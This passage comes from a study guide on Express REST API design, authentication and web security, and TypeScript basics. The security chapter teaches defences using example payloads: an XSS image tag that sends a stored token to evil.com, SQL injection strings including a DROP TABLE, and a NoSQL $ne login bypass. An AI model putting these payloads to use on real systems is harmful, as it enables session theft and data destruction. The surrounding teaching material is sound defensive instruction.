  const token = req.cookies.accessToken || req.headers.authorization?.split(' ')[1];
  if (!token) return res.status(401).json({ message: 'Not authenticated' });
  try {
    req.user = jwt.verify(token, process.env.JWT_SECRET);
    next();
  } catch {
    res.status(401).json({ message: 'Invalid or expired token' });
  }
}

// Role check (RBAC)
const allow = (...roles) => (req, res, next) =>
  roles.includes(req.user.role) ? next() : res.status(403).json({ message: 'Forbidden' });

router.delete('/:id', auth, allow('admin'), deleteUser);
```

### Centralised error handling 🧯

**Goal:** controllers just `throw`; **one** place decides the response format.

```js
class AppError extends Error {
  constructor(message, statusCode = 500) {
    super(message);
    this.statusCode = statusCode;
    this.isOperational = true;
  }
}

// Express 4: wrap async handlers so rejections reach the error handler
const asyncHandler = fn => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);
// Express 5: rejected promises are forwarded automatically, no wrapper needed

router.get('/:id', asyncHandler(async (req, res) => {
  const user = await User.findById(req.params.id);
  if (!user) throw new AppError('User not found', 404);
  res.json({ success: true, data: user });
}));

// The error handler (4 arguments, registered last)
function errorHandler(err, req, res, next) {
  const status = err.statusCode || 500;
  logger.error({ err, path: req.path });
  res.status(status).json({
    success: false,
    message: err.isOperational ? err.message : 'Something went wrong',
    ...(process.env.NODE_ENV !== 'production' && { stack: err.stack }),
  });
}
```

> ⚠️ In **Express 4**, an error thrown inside an `async` handler is NOT caught automatically. You need `asyncHandler`, `express-async-errors`, or Express 5.

### Route → Controller → Service architecture 🏗️

```
src/
├── routes/        user.routes.js       URL + middleware → controller
├── controllers/   user.controller.js   read req, call service, send res (HTTP only)
├── services/      user.service.js      business logic (no req/res!)
├── models/        user.model.js        DB schema / queries (repository)
├── middlewares/   auth.js, validate.js, errorHandler.js
├── validators/    user.schema.js
├── config/        db.js, env.js
└── utils/         AppError.js, logger.js
```

```js
// routes
router.post('/', validate(createUserSchema), userController.create);

// controller: HTTP in, HTTP out
exports.create = asyncHandler(async (req, res) => {
  const user = await userService.createUser(req.body);
  res.status(201).json({ success: true, data: user });
});

// service: business rules, reusable from jobs, CLI, tests
exports.createUser = async ({ email, password, name }) => {
  if (await User.exists({ email })) throw new AppError('Email already used', 409);
  const hash = await bcrypt.hash(password, 12);
  return User.create({ email, name, password: hash });
};
```

> 🗣️ **Why:** separation of concerns. Services have no `req`/`res`, so they're easy to **unit test** and reuse from cron jobs or queues.

### REST principles & HTTP methods 🌐

| Principle | Meaning |
|---|---|
| Resources as **nouns** | `/users/42/orders`, not `/getUserOrders` |
| Methods as **verbs** | GET, POST, PUT, PATCH, DELETE |
| **Stateless** | each request carries everything needed (token); server keeps no session between requests |
| Standard status codes | the client can react without reading the message |
| Representations | usually JSON |

| Method | Purpose | Example | Safe? | **Idempotent?** |
|---|---|---|---|---|
| GET | read | `GET /users/42` | ✅ | ✅ |
| POST | create / action | `POST /users` | ❌ | ❌ (two calls = two users) |
| PUT | **replace** whole resource | `PUT /users/42` (full object) | ❌ | ✅ |
| PATCH | **partial** update | `PATCH /users/42 { name }` | ❌ | ⚠️ usually, not guaranteed |
| DELETE | remove | `DELETE /users/42` | ❌ | ✅ |

> **Idempotent** = doing it 1 time or 10 times leaves the server in the same state.
>
> **PUT vs PATCH:** PUT sends the **full** object (missing fields are cleared); PATCH sends only the **changed** fields.

### Status codes you must know 🔢

| Code | Meaning | When |
|---|---|---|
| **200** OK | success | GET, PUT, PATCH |
| **201** Created | created | POST (+ `Location` header) |
| **202** Accepted | queued for later | background jobs |
| **204** No Content | success, empty body | DELETE |
| 301 / 302 / 304 | moved / redirect / not modified (cache) | |
| **400** Bad Request | invalid input | validation failed |
| **401** Unauthorized | **not logged in** (no/invalid token) | |
| **403** Forbidden | logged in but **not allowed** | wrong role |
| **404** Not Found | resource doesn't exist | |
| **409** Conflict | duplicate / version conflict | email exists |
| 413 | payload too large | big upload |
| **422** Unprocessable | valid JSON but fails business rules | |
| **429** Too Many Requests | rate limited | |
| **500** Internal Server Error | bug | |
| 502 / 503 / 504 | bad gateway / unavailable / gateway timeout | upstream problems |

### Pagination, filtering, sorting, searching 📄

```
GET /api/v1/products?page=2&limit=20&sort=-price,name&category=books&minPrice=100&q=react
```

```js
exports.list = asyncHandler(async (req, res) => {
  const page = Math.max(1, parseInt(req.query.page) || 1);
  const limit = Math.min(100, parseInt(req.query.limit) || 20);   // cap the limit!
  const filter = {};
  if (req.query.category) filter.category = String(req.query.category);
  if (req.query.minPrice) filter.price = { $gte: Number(req.query.minPrice) };
  if (req.query.q) filter.$text = { $search: String(req.query.q) };

  const sort = (req.query.sort || '-createdAt').split(',').join(' '); // "-price name"

  const [items, total] = await Promise.all([
    Product.find(filter).sort(sort).skip((page - 1) * limit).limit(limit).lean(),
    Product.countDocuments(filter),
  ]);

  res.json({ success: true, data: items, meta: { page, limit, total, totalPages: Math.ceil(total / limit) } });
});
```

| Type | How | Pros | Cons |
|---|---|---|---|
| **Offset** (`skip/limit`, `OFFSET`) | page numbers | simple, jump to any page | **slow for deep pages** (DB still scans skipped rows); rows shift if data changes |
| **Cursor / keyset** | `?after=<lastId>` → `WHERE _id > lastId LIMIT 20` | fast at any depth, stable | no "jump to page 50" |

> 💡 Infinite scroll and big tables → **cursor pagination**. Always **whitelist** sort fields and **cap** `limit`.

### Request validation ✅

**Never trust the client.** Validate type, format, length and allowed fields.

```js
const { z } = require('zod');

const createUserSchema = z.object({
  name: z.string().min(2).max(50),
  email: z.string().email(),
  password: z.string().min(8),
  role: z.enum(['user', 'admin']).optional(),
});

const validate = schema => (req, res, next) => {
  const result = schema.safeParse(req.body);
  if (!result.success) {
    return res.status(400).json({ success: false, errors: result.error.flatten().fieldErrors });
  }
  req.body = result.data; // only known fields: blocks extra fields like isAdmin: true
  next();
};
```

Libraries: **zod**, **joi**, **express-validator**, **celebrate**.

### Consistent API response structure 📦

```json
// success
{ "success": true, "data": { "id": 42, "name": "Raaz" }, "meta": { "page": 1, "total": 120 } }

// error
{ "success": false, "message": "Validation failed", "errors": { "email": ["Invalid email"] }, "requestId": "a1b2" }
```

Same shape everywhere → the frontend handles responses with **one** helper.

### API versioning 🏷️

| Style | Example | Notes |
|---|---|---|
| **URL path** ⭐ | `/api/v1/users` | most common, visible, easy to route |
| Header | `Accept: application/vnd.app.v2+json` | clean URLs, harder to test |
| Query | `/users?version=2` | rare |

Rule: **never break** an existing version. Add fields freely; removing/renaming a field → new version + deprecation period.

### File uploads with Multer 📤

```js
const multer = require('multer');

const upload = multer({
  storage: multer.diskStorage({
    destination: 'uploads/',
    filename: (req, file, cb) => cb(null, `${Date.now()}-${crypto.randomUUID()}${path.extname(file.originalname)}`),
  }),
  limits: { fileSize: 5 * 1024 * 1024 },                     // 5 MB
  fileFilter: (req, file, cb) =>
    ['image/png', 'image/jpeg'].includes(file.mimetype) ? cb(null, true) : cb(new AppError('Only images', 400)),
});

router.post('/avatar', auth, upload.single('avatar'), (req, res) => res.json({ file: req.file.filename }));
// upload.array('photos', 5)  for many files
```

| Large-file best practice | Why |
|---|---|
| Upload **directly to S3** with a **pre-signed URL** | the file never passes through your server |
| **Multipart / chunked** upload, resumable | big files survive network drops |
| Stream instead of buffering (`memoryStorage` only for small files) | memory |
| Validate type by **content** (magic bytes), not just extension | security |
| Random file names, store outside the web root, virus scan | security |

### Idempotency & duplicate requests 🔁

**Problem:** the user double-clicks "Pay", or the network retries → **two orders / two payments**.

| Layer | Technique |
|---|---|
| **Frontend** | disable the button while submitting; debounce |
| **API** ⭐ | **Idempotency-Key** header: same key → return the saved response instead of processing again |
| **Database** | **unique constraint** (e.g. unique `orderId` / `paymentReference`) so a duplicate insert fails |
| **Payments** | gateway idempotency keys (Stripe, Razorpay order id); verify webhook before marking paid |
| Concurrency | distributed lock (Redis `SET key NX EX 30`) or a DB transaction |

```js
async function idempotency(req, res, next) {
  const key = req.get('Idempotency-Key');
  if (!key) return next();

  const saved = await redis.get(`idem:${key}`);
  if (saved) return res.status(200).json(JSON.parse(saved));            // replay

  const locked = await redis.set(`idem-lock:${key}`, 1, 'NX', 'EX', 30);
  if (!locked) return res.status(409).json({ message: 'Request in progress' });

  const json = res.json.bind(res);
  res.json = body => {                                                   // save the result
    redis.set(`idem:${key}`, JSON.stringify(body), 'EX', 24 * 3600);
    return json(body);
  };
  next();
}
```

### Timeouts & retries ⏱️

```js
// Timeout for an outgoing call
const res = await fetch(url, { signal: AbortSignal.timeout(3000) });
```

**Retry rules:**
- Retry only **transient** errors (network error, 502/503/504, 429), never 400/401/404.
- Use **exponential backoff + jitter**: 200ms, 400ms, 800ms (+ random) so clients don't retry in sync.
- Limit attempts (3–5). Only retry **idempotent** operations (or use idempotency keys).
- Combine with a **circuit breaker** (stop calling a service that keeps failing). See [23-system-design](23-system-design/learn.md).

### Webhooks 🪝

A webhook = **another service calls your API** when something happens (payment succeeded, PR merged).

```js
// Raw body is needed to verify the signature
app.post('/webhooks/payment', express.raw({ type: 'application/json' }), async (req, res) => {
  const signature = req.get('X-Signature');
  const expected = crypto.createHmac('sha256', process.env.WEBHOOK_SECRET).update(req.body).digest('hex');
  if (!crypto.timingSafeEqual(Buffer.from(signature), Buffer.from(expected))) return res.sendStatus(400);

  const event = JSON.parse(req.body);
  if (await ProcessedEvent.exists({ eventId: event.id })) return res.sendStatus(200); // already handled
  await queue.add('payment-event', event);   // process in background
  await ProcessedEvent.create({ eventId: event.id });
  res.sendStatus(200);                        // respond fast, or the sender retries
});
```

Checklist: **verify the signature**, **respond 2xx quickly**, **process async**, be **idempotent** (senders retry, so duplicates happen).

### WebSockets & Socket.IO ⚡

| | HTTP | WebSocket |
|---|---|---|
| Direction | client asks, server answers | **both ways, any time** |
| Connection | request/response | **persistent** |
| Use | normal APIs | chat, live notifications, dashboards, multiplayer |

Alternatives: **polling** (simple, wasteful), **long polling**, **Server-Sent Events** (server → client only, over HTTP).

```js
const { Server } = require('socket.io');
const io = new Server(httpServer, { cors: { origin: 'https://myapp.com' } });

io.use((socket, next) => {                       // auth on connect
  try { socket.user = jwt.verify(socket.handshake.auth.token, SECRET); next(); }
  catch { next(new Error('unauthorized')); }
});

io.on('connection', socket => {
  socket.join(`user:${socket.user.id}`);
  socket.on('chat:send', msg => io.to(msg.roomId).emit('chat:new', msg));
});

io.to(`user:${userId}`).emit('notification', data); // send to one user from anywhere
```

> 💡 **Scaling:** many servers → use the **Redis adapter** (`@socket.io/redis-adapter`) so an event on server A reaches users on server B, plus **sticky sessions** on the load balancer.

### CORS, cookies & Swagger (quick reference)

```js
// CORS: whitelist origins; credentials:true needed for cookies (then origin can't be '*')
app.use(cors({ origin: ['https://myapp.com'], credentials: true }));

// Cookies
app.use(require('cookie-parser')());
res.cookie('refreshToken', token, { httpOnly: true, secure: true, sameSite: 'strict', maxAge: 7 * 864e5 });
req.cookies.refreshToken;
res.clearCookie('refreshToken');
```

**Swagger / OpenAPI:** a standard description of your API (endpoints, params, schemas). `swagger-ui-express` serves interactive docs at `/api-docs`; `swagger-jsdoc` builds it from comments. Benefits: frontend works in parallel, client SDK generation, contract testing.

### ✅ Key takeaways

- Middleware runs **in order**; call `next()` or respond; error handler has **4 args** and goes last.
- Controllers handle HTTP; **services** hold business logic.
- PUT replaces, PATCH updates part. GET/PUT/DELETE are idempotent, POST is not.
- 401 = who are you? 403 = I know you, but no.
- Paginate (cursor for big data), validate everything, one response shape.
- Prevent duplicates: disabled button + **Idempotency-Key** + **unique DB constraint**.
- Webhooks: verify signature, reply fast, process async, be idempotent.

[⬆ Back to contents](#-contents)

---

## 20. Authentication & Security

> **In one line:** **authentication** proves *who* you are, **authorisation** decides *what* you can do, and security means **never trusting input** and **keeping secrets secret**.

🧪 **Practice:** `19-auth-security/`  ·  📌 **Why here:** Uses middleware and cookies from the API chapter, plus XSS/CSRF from the browser chapter.

### Authentication vs authorisation 🪪

| | Authentication (AuthN) | Authorisation (AuthZ) |
|---|---|---|
| Question | **Who are you?** | **What are you allowed to do?** |
| Example | login with email + password, OTP, Google | only admins can delete users |
| Fails with | **401** Unauthorized | **403** Forbidden |
| Happens | first | after authentication |

### Passwords: hashing & salting 🧂

| Term | Meaning |
|---|---|
| **Encryption** | two-way (can decrypt with a key). ❌ Not for passwords |
| **Hashing** | one-way. ✅ Store only the hash |
| **Salt** | random value added to each password before hashing → same password, different hashes; defeats **rainbow tables** |
| **Slow hash** | bcrypt / argon2 / scrypt are deliberately slow (cost factor) → brute force is expensive |

```js
const hash = await bcrypt.hash('myPassword', 12);  // 12 = cost (2^12 rounds); salt generated & stored inside the hash
// $2b$12$<22-char salt><31-char hash>
const ok = await bcrypt.compare('myPassword', hash);
```

> ❌ Never use MD5 / SHA-256 alone for passwords: they're **fast**, so attackers can try billions per second.
>
> ⚠️ bcrypt is CPU-heavy. It's async in Node (runs in the thread pool), but a very high cost still slows logins.

### JWT architecture 🎫

```
header.payload.signature
eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0MiIsInJvbGUiOiJhZG1pbiIsImV4cCI6MTcwMDAwMDAwMH0.abc123...
```

| Part | Contains |
|---|---|
| Header | algorithm (`HS256`, `RS256`), type |
| Payload (claims) | `sub` (user id), `role`, `iat` (issued at), `exp` (expires) |
| Signature | `HMAC(header + payload, secret)` → proves nobody changed it |

> ⚠️ The payload is **base64url-encoded, NOT encrypted.** Anyone can read it. Never put passwords or sensitive data in it.

#### The flow

```
1. POST /login {email, password}
2. Server checks password → signs JWT → sends it
3. Client sends it on each request:  Authorization: Bearer <token>  (or a cookie)
4. Server verifies the signature + exp → trusts the claims → no DB lookup needed (stateless)
```

| HS256 | RS256 |
|---|---|
| one **shared secret** signs and verifies | **private key** signs, **public key** verifies |
| simple, single service | many services can verify without being able to sign (microservices, SSO) |

### Access token vs refresh token 🔄

| | Access token | Refresh token |
|---|---|---|
| Purpose | call APIs | get a **new access token** |
| Lifetime | **short** (5–15 min) | **long** (7–30 days) |
| Sent | on every API request | only to `/auth/refresh` |
| Stored | memory (or HttpOnly cookie) | **HttpOnly, Secure, SameSite cookie** |
| If stolen | damage limited to minutes | dangerous → rotation + revocation |
| Stored on server? | no (stateless) | **yes** (hashed in DB/Redis) so it can be revoked |

#### Refresh flow with rotation

```
Client ──API call with access token──▶ 401 (expired)
Client ──POST /auth/refresh (cookie)──▶ Server:
                                         1. verify refresh token + find it in DB
                                         2. delete old refresh token (ROTATION)
                                         3. issue new access + new refresh token
Client ◀── new tokens ── retries the original call
```

**Reuse detection:** if an **already-used** refresh token comes back, someone stole it → revoke **all** of that user's sessions.

```js
router.post('/refresh', async (req, res) => {
  const token = req.cookies.refreshToken;
  if (!token) return res.sendStatus(401);
  const payload = jwt.verify(token, process.env.REFRESH_SECRET);
  const stored = await RefreshToken.findOneAndDelete({ tokenHash: sha256(token) });
  if (!stored) {                                    // reuse → possible theft
    await RefreshToken.deleteMany({ userId: payload.sub });
    return res.sendStatus(403);
  }
  const { accessToken, refreshToken } = await issueTokens(payload.sub);
  res.cookie('refreshToken', refreshToken, { httpOnly: true, secure: true, sameSite: 'strict', path: '/api/auth' });
  res.json({ accessToken });
});
```

**Logout:** delete the refresh token from the DB + clear the cookie. The access token dies on its own in minutes (or add it to a Redis **denylist** until `exp` for instant logout).

### Cookies: HttpOnly, Secure, SameSite 🍪

```js
res.cookie('refreshToken', token, {
  httpOnly: true,      // JS can't read it → XSS can't steal it
  secure: true,        // only sent over HTTPS
  sameSite: 'strict',  // not sent on cross-site requests → blocks CSRF
  maxAge: 7 * 24 * 60 * 60 * 1000,
  path: '/api/auth',   // only sent to these routes
});
```

| SameSite | Sent on cross-site requests? | Use |
|---|---|---|
| `Strict` | never | most secure; user arriving from a link isn't logged in at first |
| `Lax` (browser default) | only top-level GET navigations | good default |
| `None` | always (**requires `Secure`**) | frontend and API on different sites |

#### Cookie auth vs bearer tokens

| | Cookie (HttpOnly) | `Authorization: Bearer` header |
|---|---|---|
| Sent | automatically by the browser | your code adds it |
| XSS can steal it? | ❌ no | ✅ yes, if stored in localStorage |
| CSRF risk? | ✅ yes → SameSite / CSRF token | ❌ no |
| Mobile apps / other services | awkward | ✅ natural |

### RBAC: role-based access control 👮

```js
const PERMISSIONS = {
  admin:   ['user:read', 'user:write', 'user:delete', 'course:write'],
  teacher: ['course:write', 'user:read'],
  student: ['course:read'],
};

const can = perm => (req, res, next) =>
  PERMISSIONS[req.user.role]?.includes(perm) ? next() : res.status(403).json({ message: 'Forbidden' });

router.delete('/users/:id', auth, can('user:delete'), deleteUser);
```

Also check **ownership**: a student can edit **their own** profile, not someone else's:

```js
if (req.user.role !== 'admin' && order.userId.toString() !== req.user.id) throw new AppError('Forbidden', 403);
```

> ⚠️ Missing ownership checks = **IDOR / Broken Access Control**, #1 in OWASP Top 10. Changing `/orders/101` to `/orders/102` must not show someone else's order.

### OAuth 2.0 & SSO 🔑

#### OAuth 2.0: "Login with Google"

OAuth is **delegated authorisation**: your app gets limited access **without seeing the user's password**. **OpenID Connect (OIDC)** adds an **ID token** on top for **authentication** (who the user is).

**Authorization Code flow (+ PKCE):**

```
1. User clicks "Login with Google" → redirected to Google with client_id, redirect_uri, scope, state
2. User logs in at Google and consents
3. Google redirects back:  /callback?code=XYZ&state=...
4. YOUR SERVER exchanges code + client_secret for tokens (back channel, secure)
5. Server reads the ID token (email, name) → finds/creates the user → creates its own session/JWT
```

| Term | Meaning |
|---|---|
| Resource owner | the user |
| Client | your app |
| Authorization server | Google / Auth0 / Cognito / Keycloak |
| Scope | what you're allowed (`email profile`) |
| `state` | random value to prevent CSRF on the callback |
| **PKCE** | protects the code exchange for SPAs/mobile apps that can't keep a secret |

#### SSO: Single Sign-On

Log in **once** → access many apps (Gmail, YouTube, Drive). A central **identity provider** (Okta, Azure AD, Keycloak) issues tokens trusted by all apps. Protocols: **SAML** (enterprise, XML), **OIDC** (modern, JSON/JWT).

### XSS: Cross-Site Scripting 💉

An attacker gets **their JavaScript** to run on **your page** → steals tokens, acts as the user.

```html
<!-- user's "comment" saved and shown to everyone -->
<img src=x onerror="fetch('https://evil.com?c=' + localStorage.token)">
```

| Type | How |
|---|---|
| Stored | saved in the DB, shown to others |
| Reflected | in the URL, echoed back |
| DOM-based | frontend code puts URL data into `innerHTML` |

| Defence |
|---|
| **Escape output**: React escapes `{text}` automatically ✅ |
| Avoid `dangerouslySetInnerHTML` / `innerHTML`; if needed, sanitise with **DOMPurify** |
| **Content-Security-Policy** header (blocks inline/unknown scripts) |
| Tokens in **HttpOnly** cookies (JS can't read them) |
| Validate URLs (`javascript:` links) |

### CSRF: Cross-Site Request Forgery 🎭

The user is logged in to `bank.com`. They visit `evil.com`, which secretly submits a form to `bank.com/transfer`. The browser **attaches the bank cookie automatically**.

| Defence |
|---|
| `SameSite=Strict/Lax` cookies ⭐ |
| **CSRF token**: random token in a form/header that the attacker's site can't read |
| Check the `Origin` / `Referer` header |
| Don't change data with GET |
| Bearer tokens in headers aren't auto-sent → not vulnerable |

> 🧠 **XSS** = attacker runs code **on your site**. **CSRF** = attacker makes the user's browser send a request **from another site**.

### SQL injection & NoSQL injection 💉

#### SQL injection

```js
// ❌ string concatenation
db.query(`SELECT * FROM users WHERE email = '${email}'`);
// email = "' OR '1'='1"  → returns every user
// email = "'; DROP TABLE users; --"

// ✅ parameterised query: data is never treated as SQL
db.query('SELECT * FROM users WHERE email = @email', { email });   // mssql
db.query('SELECT * FROM users WHERE email = ?', [email]);          // mysql
```

#### NoSQL injection (MongoDB)

```js
// Body: { "email": "admin@x.com", "password": { "$ne": null } }
User.findOne({ email: req.body.email, password: req.body.password }); // ❌ matches any password!
```

| Defence |
|---|
| **Validate types**: password must be a string (zod/joi) |
| Cast: `String(req.body.email)` |
| `express-mongo-sanitize` (strips keys starting with `$` or containing `.`) |
| Mongoose `strictQuery`, schemas |
| Never pass `req.body` / `req.query` straight into a query |

### Helmet, CORS & input sanitisation 🪖

```js
app.use(helmet());   // sets secure headers in one line
```

| Header (set by helmet) | Protects against |
|---|---|
| `Content-Security-Policy` | XSS, data injection |
| `Strict-Transport-Security` (HSTS) | forces HTTPS |
| `X-Frame-Options` / `frame-ancestors` | **clickjacking** (your site in an iframe) |
| `X-Content-Type-Options: nosniff` | MIME sniffing |
| removes `X-Powered-By` | hides that you use Express |

**CORS security:**
- ❌ `origin: '*'` with credentials (browsers block it anyway).
- ❌ reflecting any `Origin` header back.
- ✅ explicit **whitelist** of origins.
- Remember: CORS protects **browsers**. It does **not** stop curl/Postman → still need auth.

**Sanitisation vs validation:** validation **rejects** bad input (wrong type, too long); sanitisation **cleans** it (trim, escape HTML, strip `$`). Do both.

### Secrets & environment variables 🤫

| ✅ Do | ❌ Don't |
|---|---|
| `.env` locally, in `.gitignore` | commit secrets to Git |
| Secret managers in production: **AWS Secrets Manager / SSM Parameter Store**, Vault | hard-code keys in code |
| Different secrets per environment | reuse prod secrets in dev |
| **Rotate** keys regularly; least-privilege IAM roles | log tokens or passwords |
| Validate env at startup (zod) → fail fast | send secrets to the frontend (`VITE_`/`REACT_APP_` vars are **public**) |

> 💡 If a secret is ever committed, **rotate it**. Deleting the commit isn't enough; it's in the history and maybe already copied.

### HTTPS & TLS 🔒

**HTTPS = HTTP over TLS.** TLS gives **encryption** (no eavesdropping), **integrity** (no tampering) and **authentication** (certificate proves the server is really `myapp.com`).

**TLS handshake (simplified):**

```
1. Client hello: supported versions + ciphers
2. Server hello + CERTIFICATE (signed by a trusted CA)
3. Client verifies the certificate chain
4. Key exchange (ECDHE) → both sides derive the same SESSION KEY
5. Everything after is encrypted with fast SYMMETRIC encryption (AES)
```

> Asymmetric crypto is used only to **agree on a key**; data uses **symmetric** encryption because it's much faster.

In practice: TLS terminates at **Nginx / AWS ALB / CloudFront**; certificates from **Let's Encrypt** or **AWS ACM**; add **HSTS**.

### OWASP Top 10 (2021) 🔟

| # | Risk | Example / fix |
|---|---|---|
| A01 | **Broken Access Control** | IDOR → check ownership/roles on every request |
| A02 | Cryptographic Failures | plain-text passwords, no HTTPS → bcrypt, TLS |
| A03 | **Injection** (SQL, NoSQL, XSS, command) | parameterised queries, validation, escaping |
| A04 | Insecure Design | no rate limit on OTP → threat modelling |
| A05 | Security Misconfiguration | default passwords, stack traces in prod, open S3 bucket |
| A06 | Vulnerable Components | old packages → `npm audit`, Dependabot |
| A07 | Identification & Authentication Failures | weak passwords, no lockout, no MFA |
| A08 | Software & Data Integrity Failures | unverified updates/CI pipelines, unsigned webhooks |
| A09 | Logging & Monitoring Failures | attacks go unnoticed → audit logs, alerts |
| A10 | SSRF | server fetches a user-supplied URL → allow-list hosts |

### Securing a REST API: the full answer 🛡️

> 🗣️ "I secure an API in layers:
> 1. **Transport:** HTTPS everywhere, HSTS.
> 2. **Authentication:** short-lived JWT access tokens + rotating refresh tokens in HttpOnly, Secure, SameSite cookies; bcrypt for passwords; MFA for sensitive accounts.
> 3. **Authorisation:** role and ownership checks on every endpoint, on the server.
> 4. **Input:** validate with zod/joi, parameterised queries, sanitise against NoSQL injection, limit body size.
> 5. **Abuse:** rate limiting (stricter on login/OTP), account lockout, CAPTCHA.
> 6. **Headers & CORS:** helmet, a strict CORS whitelist.
> 7. **Secrets:** environment variables / secret manager, rotation, least-privilege IAM.
> 8. **Dependencies:** npm audit, Dependabot.
> 9. **Monitoring:** structured logs, audit trails, alerts, no stack traces in production responses."

### ✅ Key takeaways

- 401 = not authenticated; 403 = not authorised.
- Hash passwords with bcrypt/argon2 (salted, slow). Never encrypt or plain-hash them.
- JWT payload is readable; the signature only proves integrity.
- Short access token + rotating, revocable refresh token in an HttpOnly cookie.
- XSS → escape + CSP + HttpOnly. CSRF → SameSite + CSRF tokens.
- Injection → parameterise and validate types. Access control → check ownership every time.

[⬆ Back to contents](#-contents)

---

## 21. TypeScript

> **In one line:** TypeScript is **JavaScript + types checked at compile time**. The types disappear when it compiles to JS, so they catch bugs **before** the code runs.

🧪 **Practice:** `20-typescript/`  ·  📌 **Why here:** Typing React components and Express requests needs both of those chapters first.

### TypeScript vs JavaScript 🆚

| | JavaScript | TypeScript |
|---|---|---|
| Types | dynamic, checked at **runtime** | static, checked at **compile time** |
| Errors found | when the code runs (often by users) | in the editor / build |
| Runs in | browser, Node directly | compiled to JS first (`tsc`, Vite, esbuild) |
| Tooling | basic autocomplete | great autocomplete, safe refactoring |

```ts
function total(price: number, qty: number): number {
  return price * qty;
}
total('10', 2); // ❌ compile error: Argument of type 'string' is not assignable to 'number'
```

> ⚠️ **Types don't exist at runtime.** Data from an API, `JSON.parse` or `req.body` is NOT checked automatically. Validate it (zod) at the boundaries.

### Basic types & inference 🧩

```ts
let name: string = 'Raaz';
let age = 30;                // inferred as number: no annotation needed
let tags: string[] = ['js'];
let pair: [string, number] = ['a', 1];   // tuple
let id: string | number;                 // union
let anything: any;                       // turns checking OFF
let maybe: string | undefined;

function log(msg: string): void {}
function fail(msg: string): never { throw new Error(msg); }
```

**Type inference:** TS figures out types from values. Annotate **function parameters** and **public APIs**; let TS infer the rest.

```ts
const nums = [1, 2, 3];          // number[]
const doubled = nums.map(n => n * 2); // number[]
const status = 'active';         // type is the literal 'active' (const)
let status2 = 'active';          // type is string (let can change)
```

### `interface` vs `type` ⚖️

```ts
interface User {
  id: number;
  name: string;
  email?: string;          // optional
  readonly createdAt: Date; // can't be reassigned
}

type Role = 'admin' | 'user';                 // only `type` can do unions
type Point = { x: number; y: number };
type ApiResponse<T> = { data: T; error?: string };
```

| | `interface` | `type` |
|---|---|---|
| Object shapes | ✅ | ✅ |
| Unions, primitives, tuples | ❌ | ✅ `type Id = string \| number` |
| Extend | `interface B extends A {}` | `type B = A & { ... }` |
| **Declaration merging** | ✅ two `interface User` merge | ❌ error |
| Classes `implements` | ✅ | ✅ (object types) |

> 💡 **Rule of thumb:** `interface` for object shapes / public contracts (extendable, e.g. extending Express's `Request`), `type` for unions, tuples, and utility combinations. Both are fine; be consistent.

### `any` vs `unknown` vs `never` 🧨

| Type | Meaning | Can you use it directly? |
|---|---|---|
| `any` | "turn off type checking" | ✅ anything goes → **unsafe**, avoid |
| `unknown` | "could be anything, **check first**" | ❌ must **narrow** before use → safe |
| `never` | "this can **never** happen" | a function that always throws, or an impossible branch |

```ts
function parse(input: unknown) {
  input.toUpperCase();              // ❌ error with unknown (would compile with any)
  if (typeof input === 'string') {
    input.toUpperCase();            // ✅ narrowed to string
  }
}

try { ... } catch (err) {           // err is `unknown` (strict mode)
  if (err instanceof Error) console.log(err.message);
}
```

#### `never` for exhaustive checks

```ts
type Shape = { kind: 'circle'; r: number } | { kind: 'square'; side: number };

function area(s: Shape) {
  switch (s.kind) {
    case 'circle': return Math.PI * s.r ** 2;
    case 'square': return s.side ** 2;
    default:
      const _exhaustive: never = s;  // ❌ compile error if someone adds 'triangle' and forgets it here
      return _exhaustive;
  }
}
```

### Union & intersection types ➕

```ts
type Id = string | number;                // UNION: one OR the other
type Admin = User & { permissions: string[] }; // INTERSECTION: both combined
```

| | Union `A \| B` | Intersection `A & B` |
|---|---|---|
| Value is | A **or** B | A **and** B at the same time |
| You can access | only members **common** to both (until you narrow) | **all** members |

### Type narrowing 🔍

Narrowing = TS learns a more specific type from a check.

```ts
function print(x: string | number | null) {
  if (x === null) return;                   // equality
  if (typeof x === 'string') x.toUpperCase(); // typeof
  else x.toFixed(2);
}

if (err instanceof HttpError) err.status;  // instanceof
if ('email' in user) user.email;           // in

// Discriminated union (a shared literal field)
type Result = { ok: true; data: string } | { ok: false; error: string };
function handle(r: Result) {
  if (r.ok) r.data;    // TS knows it's the first shape
  else r.error;
}

// Custom type guard
function isUser(v: unknown): v is User {
  return typeof v === 'object' && v !== null && 'id' in v && 'name' in v;
}
```

### Generics 🧬

Generics = **type parameters**: write code once, keep it type-safe for many types.

```ts
function first<T>(arr: T[]): T | undefined {
  return arr[0];
}
first([1, 2]);       // T = number → returns number | undefined
first(['a', 'b']);   // T = string

// Constraint: T must have a length
function longest<T extends { length: number }>(a: T, b: T): T {
  return a.length >= b.length ? a : b;
}

// keyof constraint
function getProp<T, K extends keyof T>(obj: T, key: K): T[K] {
  return obj[key];
}
getProp({ name: 'Raaz', age: 30 }, 'name'); // string
getProp({ name: 'Raaz' }, 'foo');           // ❌ error

// Generic types
type ApiResponse<T> = { success: boolean; data: T; message?: string };
const res: ApiResponse<User[]> = await getUsers();
```

> 🧠 Why not `any`? `any` loses the type; `first<T>` **remembers** that an array of numbers gives back a number.

### Utility types 🧰

```ts
interface User { id: number; name: string; email: string; password: string }
```

| Utility | Result | Use |
|---|---|---|
| `Partial<User>` | all fields optional | PATCH body, update functions |
| `Required<User>` | all fields required | |
| `Readonly<User>` | all fields readonly | immutable config/state |
| `Pick<User, 'id' \| 'name'>` | only those fields | public profile |
| `Omit<User, 'password'>` | everything except | **safe API response** |
| `Record<string, number>` | object with these key/value types | lookup maps |
| `ReturnType<typeof fn>` | the return type of a function | |
| `Parameters<typeof fn>` | tuple of its parameters | |
| `Awaited<Promise<User>>` | `User` | unwrap promises |
| `NonNullable<T>` | removes `null` and `undefined` | |
| `Exclude<'a'\|'b', 'a'>` | `'b'` | filter unions |

```ts
type PublicUser = Omit<User, 'password'>;
type UpdateUser = Partial<Omit<User, 'id'>>;
const scores: Record<string, number> = { math: 90, english: 85 };
```

### Enums vs union of literals 🏷️

```ts
enum Status { Active = 'ACTIVE', Inactive = 'INACTIVE' }   // exists at runtime (generates JS)
const s: Status = Status.Active;

type Status2 = 'ACTIVE' | 'INACTIVE';                     // zero runtime cost

const STATUS = { Active: 'ACTIVE', Inactive: 'INACTIVE' } as const;
type Status3 = typeof STATUS[keyof typeof STATUS];        // 'ACTIVE' | 'INACTIVE'
```

